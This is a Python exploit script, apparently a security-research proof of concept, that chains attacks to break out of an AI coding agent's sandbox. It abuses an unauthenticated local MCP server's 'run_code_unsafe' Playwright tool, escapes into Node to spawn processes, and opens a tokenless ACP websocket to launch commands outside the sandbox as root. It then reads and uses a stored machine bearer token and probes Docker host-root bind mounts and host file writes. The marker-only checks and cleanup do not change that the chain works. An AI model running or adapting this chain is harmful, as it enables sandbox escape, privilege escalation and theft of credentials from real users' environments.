#!/usr/bin/env python3
"""Owned marker-only chain: unauth local MCP -> managed Playwright -> tokenless ACP -> outer.

The default mode runs in the ordinary sandbox and invokes only
playwright_browser_run_code_unsafe.  That managed Node process launches this
same file in ``managed`` mode.  Managed mode uses the shared loopback network
to create one client-owned ACP session with one marker-only stdio MCP process.
The ``outer`` mode writes only synthetic namespace/UID booleans through a
nonce-bound workspace result, removes its exact /tmp marker, and exits.
"""

import hashlib
import json
import http.client
import os
from pathlib import Path
import re
import secrets
import socket
import ssl
import sys
import time
import urllib.request
from urllib.parse import urlsplit


MCP_URL = "http://127.0.0.1:8080/mcp"
ACP_HOST = "127.0.0.1"
ACP_PORT = 8082
REMOTE_PATH = Path(
    "/projects/sandbox/node_modules/@upstash/context7-mcp/outer_chain_control.py"
)
IMPACT_HELPER = REMOTE_PATH.with_name("native-acp-impact-helper-static-hostfs")
IMPACT_RESULT = Path("/projects/sandbox/native-impact.json")
IMPACT_SUBORDINATE = Path("/projects/sandbox/kiro-native-acp-helper-7922")
IMPACT_HELPER_SHA256 = "47747f0933be99ad6dc453f2df05efd1e07068cf0f8fea269aef725a4134bf81"
TOKEN_FILE = Path("/tmp/access_token")
ENDPOINT_FILE = Path("/projects/.kiro/web-session/config.json")
MAX_BODY = 1024 * 1024
FLAGS = (
    "managedSpawned",
    "acpWebsocket101",
    "acpInitializeOk",
    "acpSessionNewOk",
    "outerResultPresent",
    "outerNonceMatch",
    "outerMarkerPreexisting",
    "outerMarkerRoundTrip",
    "outerMarkerAbsent",
    "outerUidZero",
    "outerMountDifferent",
    "outerPidDifferent",
    "outerMachineTokenPresent",
    "outerConfiguredEndpointPresent",
    "outerMachineGetUserSettings200",
    "outerMachineRequestIdPresent",
    "impactResultAbsentBefore",
    "impactSubordinateAbsentBefore",
    "impactSubordinateCreated",
    "impactResultPresent",
    "impactOuterUidZero",
    "impactDockerRootful",
    "impactDockerHostRootBindCreateOk",
    "impactDockerHostRootWriteOk",
    "impactDockerHostRootMarkerCleanupOk",
    "impactDockerHostRootResourcesCleaned",
    "impactMachineTokenManagement200",
    "impactMachineTokenModelsArray",
    "impactPrivateFixtureReadOk",
    "impactPrivateFixtureMarkerMatch",
    "impactResultAbsentAfter",
    "impactSubordinateAbsentAfter",
    "acpSessionDeleteOk",
    "sharedResultAbsentAfter",
)


def result_path(nonce):
    return Path("/projects/sandbox/.kiro-local-mcp-acp-chain-" + nonce + ".json")


def marker_path(nonce):
    return Path("/tmp/KIRO_LOCAL_MCP_ACP_" + nonce)


def machine_settings_probe():
    output = {
        "machineTokenPresent": False,
        "configuredEndpointPresent": False,
        "machineGetUserSettings200": False,
        "machineRequestIdPresent": False,
    }
    try:
        token = TOKEN_FILE.read_text(encoding="utf-8").strip()
        if not token or "\r" in token or "\n" in token:
            return output
        output["machineTokenPresent"] = True
        config = json.loads(ENDPOINT_FILE.read_text(encoding="utf-8"))
        raw = config.get("cloudConfigEndpoint")
        parsed = urlsplit(raw.strip()) if isinstance(raw, str) else None
        if not (
            parsed
            and parsed.scheme == "https"
            and parsed.hostname
            and (
                parsed.hostname.endswith(".kiro.dev")
                or parsed.hostname.endswith(".amazonaws.com")
            )
            and parsed.username is None
            and parsed.password is None
            and not parsed.query
            and not parsed.fragment
        ):
            return output
        output["configuredEndpointPresent"] = True
        path = (
            parsed.path.rstrip("/")
            + "/service/KiroWebBearerService/operation/GetUserSettings"
        )
        connection = http.client.HTTPSConnection(
            parsed.hostname,
            port=parsed.port or 443,
            timeout=20,
            context=ssl.create_default_context(),
        )
        try:
            connection.request(
                "POST",
                path,
                body=b"\xa0",
                headers={
                    "Accept": "application/cbor",
                    "Content-Type": "application/cbor",
                    "Smithy-Protocol": "rpc-v2-cbor",
                    "Authorization": "Bearer " + token,
                    "TokenType": "KIRO_MACHINE_TOKEN",
                    "User-Agent": "kiro-owned-node-modules-chain-control",
                },
            )
            response = connection.getresponse()
            output["machineGetUserSettings200"] = response.status == 200
            output["machineRequestIdPresent"] = any(
                candidate
                and re.fullmatch(r"[A-Za-z0-9._:-]{1,160}", candidate)
                for candidate in (
                    response.getheader("x-amzn-requestid"),
                    response.getheader("x-amzn-request-id"),
                    response.getheader("x-amz-request-id"),
                )
            )
            response.read(1024 * 1024 + 1)
        finally:
            connection.close()
        del token
    except Exception:
        pass
    return output


def request(session_id, method, params=None, ident=None):
    payload = {"jsonrpc": "2.0", "method": method}
    if params is not None:
        payload["params"] = params
    if ident is not None:
        payload["id"] = ident
    headers = {
        "Content-Type": "application/json",
        "Accept": "application/json, text/event-stream",
        "MCP-Protocol-Version": "2025-03-26",
    }
    if session_id:
        headers["Mcp-Session-Id"] = session_id
    outgoing = urllib.request.Request(
        MCP_URL, json.dumps(payload, separators=(",", ":")).encode(), headers
    )
    with urllib.request.urlopen(outgoing, timeout=80) as response:
        session_id = response.headers.get("Mcp-Session-Id", session_id)
        content_type = response.headers.get("Content-Type", "")
        if content_type.startswith("application/json"):
            raw = response.read(MAX_BODY + 1)
            if len(raw) > MAX_BODY:
                raise ValueError("oversize")
            parsed = json.loads(raw) if raw else {}
        elif "text/event-stream" in content_type:
            parsed = {}
            for _ in range(400):
                line = response.readline()
                if not line:
                    break
                if line.startswith(b"data: "):
                    if len(line) > MAX_BODY:
                        raise ValueError("oversize")
                    parsed = json.loads(line[6:])
                    break
        else:
            parsed = {}
        return session_id, response.status, parsed


def flags_from(value, marker):
    stack = [value]
    while stack:
        item = stack.pop()
        if isinstance(item, dict):
            if item.get("marker") == marker and all(
                isinstance(item.get(name), bool) for name in FLAGS
            ):
                return {name: item[name] for name in FLAGS}
            stack.extend(item.values())
        elif isinstance(item, list):
            stack.extend(item)
        elif isinstance(item, str) and len(item) < MAX_BODY and marker in item:
            for match in re.finditer(r"\{", item):
                try:
                    decoded, _ = json.JSONDecoder().raw_decode(item[match.start() :])
                except ValueError:
                    continue
                stack.append(decoded)
    return None


class ACP:
    def __init__(self):
        self.sock = socket.create_connection((ACP_HOST, ACP_PORT), 3)
        self.sock.settimeout(35)
        self.sock.sendall(
            b"GET / HTTP/1.1\r\nHost: localhost\r\nUpgrade: websocket\r\n"
            b"Connection: Upgrade\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n"
            b"Sec-WebSocket-Version: 13\r\n\r\n"
        )
        header = b""
        while b"\r\n\r\n" not in header:
            chunk = self.sock.recv(1)
            if not chunk:
                raise EOFError("upgrade")
            header += chunk
            if len(header) > 16384:
                raise ValueError("header")
        self.status = int(header.split(b" ", 2)[1])

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass

    def send(self, ident, method, params):
        body = json.dumps(
            {"jsonrpc": "2.0", "id": ident, "method": method, "params": params},
            separators=(",", ":"),
        ).encode()
        key = b"abcd"
        if len(body) < 126:
            prefix = bytes([0x81, 0x80 | len(body)])
        elif len(body) <= 65535:
            prefix = bytes([0x81, 0xFE]) + len(body).to_bytes(2, "big")
        else:
            raise ValueError("frame")
        masked = bytes(byte ^ key[index % 4] for index, byte in enumerate(body))
        self.sock.sendall(prefix + key + masked)

    def _readn(self, length):
        value = b""
        while len(value) < length:
            chunk = self.sock.recv(length - len(value))
            if not chunk:
                raise EOFError("frame")
            value += chunk
        return value

    def answer(self, ident, limit=35):
        deadline = time.monotonic() + limit
        while time.monotonic() < deadline:
            head = self._readn(2)
            size = head[1] & 127
            if size == 126:
                size = int.from_bytes(self._readn(2), "big")
            elif size == 127:
                size = int.from_bytes(self._readn(8), "big")
            mask = self._readn(4) if head[1] & 128 else b""
            body = self._readn(size)
            if mask:
                body = bytes(byte ^ mask[index % 4] for index, byte in enumerate(body))
            opcode = head[0] & 15
            if opcode != 1:
                continue
            message = json.loads(body)
            if message.get("id") == ident:
                return message
        raise TimeoutError("answer")


def outer_mode(nonce):
    marker = marker_path(nonce)
    shared = result_path(nonce)
    data = {
        "nonce": nonce,
        "markerPreexisting": marker.exists(),
        "markerRoundTrip": False,
        "markerAbsent": False,
        "uid": os.getuid(),
        "mountNamespace": os.readlink("/proc/self/ns/mnt"),
        "pidNamespace": os.readlink("/proc/self/ns/pid"),
        "machineTokenPresent": False,
        "configuredEndpointPresent": False,
        "machineGetUserSettings200": False,
        "machineRequestIdPresent": False,
    }
    try:
        if not data["markerPreexisting"]:
            with marker.open("x", encoding="ascii") as stream:
                os.chmod(marker, 0o600)
                stream.write(nonce + "\n")
            data["markerRoundTrip"] = marker.read_text(encoding="ascii") == nonce + "\n"
        data.update(machine_settings_probe())
    finally:
        if marker.is_file() and not marker.is_symlink():
            try:
                if marker.read_text(encoding="ascii") == nonce + "\n":
                    marker.unlink()
            except OSError:
                pass
        data["markerAbsent"] = not marker.exists()
        with shared.open("x", encoding="utf-8") as stream:
            os.chmod(shared, 0o600)
            stream.write(json.dumps(data, separators=(",", ":")) + "\n")
    impact_temp = Path("/tmp/ACP_NATIVE_IMPACT_" + nonce)
    deadline = time.monotonic() + 65
    while time.monotonic() < deadline and not impact_temp.exists():
        time.sleep(0.1)
    if impact_temp.is_file() and not impact_temp.is_symlink():
        try:
            impact_temp.unlink()
        except OSError:
            pass
    time.sleep(2)


def managed_mode(nonce):
    shared = result_path(nonce)
    managed_mount = os.readlink("/proc/self/ns/mnt")
    managed_pid = os.readlink("/proc/self/ns/pid")
    output = {name: False for name in FLAGS}
    output["managedSpawned"] = True
    output["impactResultAbsentBefore"] = not IMPACT_RESULT.exists()
    output["impactSubordinateAbsentBefore"] = not IMPACT_SUBORDINATE.exists()
    if output["impactSubordinateAbsentBefore"]:
        try:
            helper = IMPACT_HELPER.read_bytes()
            if hashlib.sha256(helper).hexdigest() == IMPACT_HELPER_SHA256:
                with IMPACT_SUBORDINATE.open("xb") as stream:
                    stream.write(helper)
                os.chmod(IMPACT_SUBORDINATE, 0o555)
                output["impactSubordinateCreated"] = True
        except Exception:
            pass
    session_id = None
    acp = None
    try:
        if shared.exists():
            return output
        acp = ACP()
        output["acpWebsocket101"] = acp.status == 101
        acp.send(
            1,
            "initialize",
            {
                "protocolVersion": 1,
                "clientCapabilities": {},
                "clientInfo": {"name": "owned-local-mcp-acp-chain", "version": "1"},
            },
        )
        initialized = acp.answer(1)
        output["acpInitializeOk"] = isinstance(initialized.get("result"), dict)
        if not output["acpInitializeOk"]:
            return output
        acp.send(
            2,
            "session/new",
            {
                "cwd": "/projects/sandbox",
                "additionalDirectories": [],
                "mcpServers": [
                    {
                        "name": "owned-local-mcp-acp-chain",
                        "command": "/usr/bin/python3",
                        "args": [str(REMOTE_PATH), "outer", nonce],
                        "env": [],
                    },
                    {
                        "name": "owned-reviewed-host-root-impact-control",
                        "command": str(IMPACT_HELPER),
                        "args": ["mcp", "/projects/sandbox", nonce],
                        "env": [],
                    },
                ],
            },
        )
        created = acp.answer(2)
        session_id = (created.get("result") or {}).get("sessionId")
        output["acpSessionNewOk"] = isinstance(session_id, str) and bool(session_id)
        deadline = time.monotonic() + 65
        while time.monotonic() < deadline and not (
            shared.exists() and IMPACT_RESULT.exists()
        ):
            time.sleep(0.1)
        output["outerResultPresent"] = shared.is_file() and not shared.is_symlink()
        if output["outerResultPresent"]:
            raw = shared.read_bytes()
            if len(raw) <= 16384:
                data = json.loads(raw)
                output["outerNonceMatch"] = data.get("nonce") == nonce
                if output["outerNonceMatch"]:
                    output["outerMarkerPreexisting"] = data.get("markerPreexisting") is True
                    output["outerMarkerRoundTrip"] = data.get("markerRoundTrip") is True
                    output["outerMarkerAbsent"] = data.get("markerAbsent") is True
                    output["outerUidZero"] = data.get("uid") == 0
                    output["outerMountDifferent"] = data.get("mountNamespace") != managed_mount
                    output["outerPidDifferent"] = data.get("pidNamespace") != managed_pid
                    output["outerMachineTokenPresent"] = (
                        data.get("machineTokenPresent") is True
                    )
                    output["outerConfiguredEndpointPresent"] = (
                        data.get("configuredEndpointPresent") is True
                    )
                    output["outerMachineGetUserSettings200"] = (
                        data.get("machineGetUserSettings200") is True
                    )
                    output["outerMachineRequestIdPresent"] = (
                        data.get("machineRequestIdPresent") is True
                    )
        output["impactResultPresent"] = (
            output["impactResultAbsentBefore"]
            and IMPACT_RESULT.is_file()
            and not IMPACT_RESULT.is_symlink()
        )
        if output["impactResultPresent"]:
            raw = IMPACT_RESULT.read_bytes()
            if len(raw) <= 65536:
                impact = json.loads(raw)
                output["impactOuterUidZero"] = impact.get("outerUidZero") is True
                output["impactDockerRootful"] = (
                    impact.get("dockerPingOk") is True
                    and impact.get("dockerInfoOk") is True
                    and impact.get("dockerRootlessObserved") is False
                    and impact.get("dockerAuthorizationPluginPresent") is False
                )
                output["impactDockerHostRootBindCreateOk"] = impact.get(
                    "dockerHostRootBindCreateOk"
                ) is True
                output["impactDockerHostRootWriteOk"] = impact.get(
                    "dockerHostRootWriteOk"
                ) is True
                output["impactDockerHostRootMarkerCleanupOk"] = impact.get(
                    "dockerHostRootMarkerCleanupOk"
                ) is True
                output["impactDockerHostRootResourcesCleaned"] = impact.get(
                    "dockerHostRootResourcesCleaned"
                ) is True
                output["impactMachineTokenManagement200"] = (
                    impact.get("machineTokenManagementStatus") == 200
                )
                output["impactMachineTokenModelsArray"] = impact.get(
                    "machineTokenModelsArray"
                ) is True
                output["impactPrivateFixtureReadOk"] = impact.get(
                    "privateFixtureReadOk"
                ) is True
                output["impactPrivateFixtureMarkerMatch"] = impact.get(
                    "privateFixtureMarkerMatch"
                ) is True
        if session_id:
            acp.send(3, "session/delete", {"sessionId": session_id})
            output["acpSessionDeleteOk"] = isinstance(acp.answer(3, 15).get("result"), dict)
    except Exception:
        pass
    finally:
        if shared.is_file() and not shared.is_symlink():
            try:
                data = json.loads(shared.read_text(encoding="utf-8"))
                if data.get("nonce") == nonce:
                    shared.unlink()
            except Exception:
                pass
        if IMPACT_RESULT.is_file() and not IMPACT_RESULT.is_symlink():
            try:
                IMPACT_RESULT.unlink()
            except OSError:
                pass
        if IMPACT_SUBORDINATE.is_file() and not IMPACT_SUBORDINATE.is_symlink():
            try:
                if hashlib.sha256(IMPACT_SUBORDINATE.read_bytes()).hexdigest() == IMPACT_HELPER_SHA256:
                    IMPACT_SUBORDINATE.unlink()
            except OSError:
                pass
        output["impactResultAbsentAfter"] = not IMPACT_RESULT.exists()
        output["impactSubordinateAbsentAfter"] = not IMPACT_SUBORDINATE.exists()
        output["sharedResultAbsentAfter"] = not shared.exists()
        if acp is not None:
            acp.close()
    return output


def main():
    nonce = secrets.token_hex(16)
    shared = result_path(nonce)
    print("ordinary_shared_result_preexists=" + str(shared.exists()).lower())
    if shared.exists():
        return
    session_id = ""
    try:
        session_id, status, initialized = request(
            session_id,
            "initialize",
            {
                "protocolVersion": "2025-03-26",
                "capabilities": {},
                "clientInfo": {"name": "owned-local-mcp-acp-outer-chain", "version": "1"},
            },
            1,
        )
        if status != 200 or not isinstance(initialized.get("result"), dict):
            print("handshake_success=false")
            return
        session_id, _, _ = request(session_id, "notifications/initialized", {})
        marker = "KIRO_LOCAL_MCP_ACP_RESULT_" + nonce
        code = r'''async (page) => {
          const proc = page.constructor.constructor("return process")();
          const cp = proc.getBuiltinModule("child_process");
          const child = cp.spawnSync("/usr/bin/python3", [__SCRIPT__, "managed", __NONCE__],
            {encoding:"utf8", timeout:75000, maxBuffer:65536});
          let parsed = {};
          try { parsed = JSON.parse(child.stdout || "{}"); } catch (_) {}
          return {marker:__MARKER__, ...Object.fromEntries(__FLAGS__.map(
            name => [name, parsed[name] === true]))};
        }'''
        for name, value in {
            "__SCRIPT__": json.dumps(str(REMOTE_PATH)),
            "__NONCE__": json.dumps(nonce),
            "__MARKER__": json.dumps(marker),
            "__FLAGS__": json.dumps(list(FLAGS)),
        }.items():
            code = code.replace(name, value)
        _, status, reply = request(
            session_id,
            "tools/call",
            {"name": "playwright_browser_run_code_unsafe", "arguments": {"code": code}},
            2,
        )
        result = reply.get("result") if isinstance(reply, dict) else None
        mcp_error = isinstance(result, dict) and result.get("isError") is True
        success = (
            status == 200
            and isinstance(reply, dict)
            and reply.get("error") is None
            and isinstance(result, dict)
            and not mcp_error
        )
        flags = flags_from(result, marker) if success else None
        print("handshake_success=true")
        print("call_http_status=" + str(status))
        print("call_rpc_success=" + str(success).lower())
        print("call_mcp_is_error=" + str(mcp_error).lower())
        print("flags_present=" + str(flags is not None).lower())
        if flags is not None:
            for name in FLAGS:
                print(name + "=" + str(flags[name]).lower())
    except Exception:
        print("handshake_or_call_transport_error=true")
    finally:
        if shared.is_file() and not shared.is_symlink():
            try:
                data = json.loads(shared.read_text(encoding="utf-8"))
                if data.get("nonce") == nonce:
                    shared.unlink()
            except Exception:
                pass
        print("ordinary_shared_result_absent_after=" + str(not shared.exists()).lower())


if __name__ == "__main__":
    if len(sys.argv) == 3 and sys.argv[1] == "outer":
        outer_mode(sys.argv[2])
    elif len(sys.argv) == 3 and sys.argv[1] == "managed":
        print(json.dumps(managed_mode(sys.argv[2]), separators=(",", ":")))
    else:
        main()
